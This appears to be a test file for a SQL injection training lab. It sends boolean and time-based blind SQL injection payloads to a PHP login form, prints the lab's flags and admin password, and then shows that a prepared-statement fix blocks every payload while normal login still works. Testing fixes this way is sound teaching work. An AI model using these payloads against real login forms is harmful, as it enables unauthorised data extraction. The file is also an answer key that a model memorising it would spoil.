"""Prove the documented solution (solution.md): both blind channels answer
yes/no questions, the documented fix silences them, and normal use still works
after it.

Spoilers: the payloads, the flags and the fix are exactly the ones documented
in solution.md.
"""
import re
import unittest

from solution import Solution


# solution.md, "The fix": a prepared statement instead of interpolation.
FIX = """<?php
$user = $_POST["username"];
$pass = $_POST["password"];

$stmt = $db->prepare("SELECT * FROM `users` WHERE username = ? AND password = ?");
$stmt->bind_param("ss", $user, $pass);
$stmt->execute();
$result = $stmt->get_result();
?>
"""

WELCOME = "Welcome!"
WRONG = "your login data is wrong"

# solution.md, "Walkthrough": each question with the answer the page gives.
BOOLEAN = {
    "right character": ("admin' AND SUBSTRING(password,1,1)='T' -- -", WELCOME),
    "wrong character": ("admin' AND SUBSTRING(password,1,1)='X' -- -", WRONG),
    "admin password": ("admin' AND password LIKE 'T0ughW0rKd0ne?' -- -", WELCOME),
    "hidden table": ("admin' AND (SELECT text FROM hidden LIMIT 1) LIKE 'FinA11yD0ne!1!' -- -",
                     WELCOME),
}
SLEEP_IF_RIGHT = "admin' AND IF(SUBSTRING(password,1,1)='T', SLEEP(2), 0) -- -"
SLEEP_IF_WRONG = "admin' AND IF(SUBSTRING(password,1,1)='X', SLEEP(2), 0) -- -"


def login(username, password="x"):
    return {"username": username, "password": password}


class SqliBlindSolution(Solution, unittest.TestCase):
    def query_ms(self, form):
        """The query runtime that the Hints panel reports."""
        text = self.page("", form, level=1)
        found = re.search(r"Query runtime:</strong> ([\d.]+) ms", text)
        self.assertIsNotNone(found, "the page shows no query runtime")
        return float(found[1])

    def test_documented_solution(self):
        with self.subTest("the documented attack reaches its documented goal"):
            for name, (payload, answer) in BOOLEAN.items():
                with self.subTest(payload=name):
                    self.shows(answer, "", login(payload))
            with self.subTest(payload="timing"):
                # Compared with a wrong guess, so a slow machine does not matter.
                right, wrong = self.query_ms(login(SLEEP_IF_RIGHT)), self.query_ms(login(SLEEP_IF_WRONG))
                self.assertGreater(right - wrong, 1500)
        with self.subTest("the documented fix stops the same attack"):
            self.save_fix(FIX)
            first = login(BOOLEAN["right character"][0])
            self.until(lambda: WRONG in self.page("", first),
                       "the fix does not stop the right character payload")
            for payload in [payload for payload, _ in BOOLEAN.values()] + [SLEEP_IF_RIGHT, SLEEP_IF_WRONG]:
                with self.subTest(payload=payload):
                    self.shows(WRONG, "", login(payload))
            with self.subTest(payload="timing"):
                failed_login = self.query_ms(login("test", "wrong"))
                self.assertLess(self.query_ms(login(SLEEP_IF_RIGHT)) - failed_login, 500)
        with self.subTest("normal use still works after the fix"):
            self.shows(WELCOME, "", login("test", "123456"))
            self.shows(WRONG, "", login("test", "wrong"))
